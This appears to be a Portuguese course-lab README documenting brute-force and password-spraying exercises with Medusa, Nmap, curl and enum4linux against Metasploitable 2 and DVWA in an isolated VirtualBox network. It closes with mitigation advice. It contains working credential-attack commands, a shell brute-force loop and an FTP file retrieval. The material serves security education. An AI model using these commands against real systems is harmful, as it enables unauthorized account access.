# Desafio de Força Bruta — Kali Linux + Medusa (DIO)

Projeto prático desenvolvido para o desafio da DIO sobre ataques de força bruta e password spraying, utilizando **Kali Linux**, **Medusa** e os ambientes vulneráveis **Metasploitable 2** e **DVWA**, em laboratório isolado no VirtualBox.

> ⚠️ Todo o conteúdo abaixo foi executado exclusivamente em um ambiente de laboratório isolado (rede interna do VirtualBox), sem conexão com a internet ou com sistemas reais. O objetivo é estudo de segurança ofensiva e defensiva.

## Sumário

- [Ambiente e rede](#ambiente-e-rede)
- [Reconhecimento e enumeração (Nmap)](#reconhecimento-e-enumeração-nmap)
- [Cenário 1 — Força bruta em FTP](#cenário-1--força-bruta-em-ftp)
- [Cenário 2 — Força bruta em formulário web (DVWA)](#cenário-2--força-bruta-em-formulário-web-dvwa)
- [Cenário 3 — Enumeração SMB + Password Spraying](#cenário-3--enumeração-smb--password-spraying)
- [Recomendações de mitigação](#recomendações-de-mitigação)
- [Ferramentas relacionadas (contexto)](#ferramentas-relacionadas-contexto)
- [Referências](#referências)

---

## Ambiente e rede

| Máquina | Papel | IP |
|---|---|---|
| Kali Linux (`kali01pentet`) | Atacante | `192.168.56.20/24` |
| Metasploitable 2 | Alvo | `192.168.56.10/24` |

- Hypervisor: **VirtualBox**, com as duas VMs em **Rede Interna** (`intnet`), isolando o tráfego do laboratório da rede local/física.
- Sem servidor DHCP ativo na rede interna → IPs configurados manualmente.

**Configuração do alvo (Metasploitable 2):**
```bash
sudo ifconfig eth0 192.168.56.10 netmask 255.255.255.0 up
```

**Configuração do atacante (Kali):**
```bash
sudo ip addr add 192.168.56.20/24 dev eth0
ping -c 3 192.168.56.10   # teste de conectividade
```

**Reversão do IP estático no Kali** (pós-laboratório):
```bash
sudo ip addr del 192.168.56.20/24 dev eth0
# ou, para limpar tudo:
sudo ip addr flush dev eth0
```

---

## Reconhecimento e enumeração (Nmap)

Descoberta de portas, serviços e versões no alvo:

```bash
nmap -sV 192.168.56.10
nmap -sC -sV -O 192.168.56.10
nmap -p- -sV 192.168.56.10
sudo nmap -v -T4 -sS -Pn --open 192.168.56.10
```

- `-sS`: SYN scan (half-open), mais rápido e discreto.
- `-Pn`: ignora etapa de ping (host assumido online).
- `--open`: mostra apenas portas abertas.
- `-sC -sV -O`: scripts padrão + versões + detecção de SO.

Serviços relevantes encontrados no alvo: **FTP (21)**, **SSH (22)**, **HTTP (80 — DVWA)**, **SMB/NetBIOS (139/445)**, entre outros.

---

## Cenário 1 — Força bruta em FTP

**Wordlists usadas:**

`usersTeste.txt`
```
user
msfadmin
admin
root
```

`pass.txt`
```
123456
password
qwerty
msfadmin
```

**Ataque com Medusa:**
```bash
medusa -h 192.168.56.10 -U usersTeste.txt -P pass.txt -M ftp -t 6 -F
```
- `-M ftp`: módulo FTP.
- `-t 6`: 6 threads concorrentes.
- `-F`: interrompe ao encontrar a primeira credencial válida.

**Validação manual da credencial encontrada:**
```bash
ftp 192.168.56.10
```
Após login bem-sucedido (`230 Login successful.`), foi possível navegar e extrair um arquivo do servidor como prova de acesso:
```
ftp> ls
ftp> get ca-key.pem
ftp> !cat ca-key.pem
```

---

## Cenário 2 — Força bruta em formulário web (DVWA)

Ambiente acessado em: `http://192.168.56.10/dvwa` (nível de segurança testado: **High**).

**Investigação manual do formulário** (antes de automatizar): usando o DevTools (F12 → Network → requisição `POST`) para identificar os parâmetros reais enviados no login (`username`, `password`, `Login`).

**Validação do comportamento do servidor via `curl`:**
```bash
curl -i -X POST -d "username=admin&password=password&Login=Login" http://192.168.56.10/dvwa/login.php
```

**Script em shell para testar a combinação de listas** (`users.txt` x `pass.txt`), inspecionando o cabeçalho `Location` da resposta HTTP:
```bash
while IFS= read -r u; do
  while IFS= read -r p; do
    loc=$(curl -s -i -X POST -d "username=${u}&password=${p}&Login=Login" \
      http://192.168.56.10/dvwa/login.php \
      | awk -F': ' 'tolower($1)=="location"{print $2}' | tr -d '\r')
    echo "user=${u} pass=${p} -> Location: ${loc}"
  done < pass.txt
done < users.txt
```

**Resultado:** credencial válida encontrada — `user=admin pass=password` redirecionou para `index.php` (login bem-sucedido), ao contrário das demais combinações testadas, que permaneceram em `login.php` (login falho).

**Tentativa de automação com Medusa (módulo `web-form`):**
```bash
medusa -M web-form -q   # consulta os parâmetros esperados pelo módulo

medusa -h 192.168.56.10 -U users.txt -P pass.txt -M web-form \
  -m FORM:"/dvwa/login.php" \
  -m FORM-DATA:"POST?username=&password=&Login=Login" \
  -m DENY-SIGNAL:"Login failed" \
  -t 2
```

---

## Cenário 3 — Enumeração SMB + Password Spraying

Simula um ambiente corporativo mal configurado, com usuários e senhas fracas expostos via SMB/Samba.

**Enumeração (sessão anônima / null session):**
```bash
enum4linux -u "" -p "" -a 192.168.56.10 | tee enum4_output.txt
```
Informações extraídas: nome do workgroup, nome da máquina, compartilhamentos (*shares*) disponíveis e lista de usuários válidos do sistema.

**Wordlists geradas a partir da enumeração:**

`smb_user.txt`
```
user
msfadmin
service
```

`senhas_spray.txt`
```
password
123456
Welcome123
msfadmin
```

**Password Spraying com Medusa:**
```bash
medusa -h 192.168.56.10 -U smb_user.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
```
- Diferente do brute force tradicional (muitas senhas contra 1 usuário), o **password spraying** testa poucas senhas comuns contra **todos** os usuários enumerados — reduzindo o risco de bloqueio de conta.
- Retorno `ACCOUNT FOUND` indica autenticação SMB válida para a combinação usuário/senha.

**Verificação de nível de privilégio (autenticar ≠ ser administrador):**
```bash
smbclient -L //192.168.56.10 -U msfadmin
```
Compartilhamentos como `/tmp` aceitam acesso amplo; já recursos administrativos (`ADMIN$`, `C$`) só retornam `Access Allowed` para contas com privilégios elevados — esse é o verdadeiro indicador de controle administrativo sobre o alvo.

---

## Recomendações de mitigação

- **Rate limiting e bloqueio de tentativas:** Fail2Ban, UFW/firewall e limites no proxy reverso.
- **Autenticação multifator (2FA/MFA)** em todos os serviços expostos, especialmente em formulários de login web.
- **CAPTCHA** combinado a rate limiting em formulários públicos, para frear automação (como o ataque do Cenário 2).
- **Desativar sessões anônimas (null session) em SMB** e restringir o serviço a redes internas, nunca exposto publicamente.
- **Políticas de senha forte** — eliminar senhas fracas/padrão (`123456`, `password`, `admin`) e evitar reuso entre contas.
- **HTTPS obrigatório** sempre que houver Basic Auth ou formulários de login (evita captura de credenciais em texto claro).
- **Reduzir a superfície de ataque:** manter abertas apenas as portas estritamente necessárias; auditar com `ss -tulpn` o que realmente está escutando no servidor.
- **Monitoramento de logs de autenticação** (ex.: `/var/log/auth.log`, logs do SMB/Samba) para detectar tentativas repetidas de login.

---

## Ferramentas relacionadas (contexto)

Durante o estudo, também foram abordadas (sem uso prático neste desafio) outras ferramentas de teste de autenticação por força bruta: **Hydra**, **Ncrack**, **John the Ripper** (quebra offline de hashes), **WPScan** (específico para WordPress) e **Patator** (ataques modulares e configuráveis).

---

## Referências

- [Kali Linux](https://www.kali.org/)
- [DVWA – Damn Vulnerable Web Application](https://github.com/digininja/DVWA)
- [Medusa – Documentação](http://foofus.net/goons/jmk/medusa/medusa.html)
- [Nmap – Manual Oficial](https://nmap.org/book/man.html)
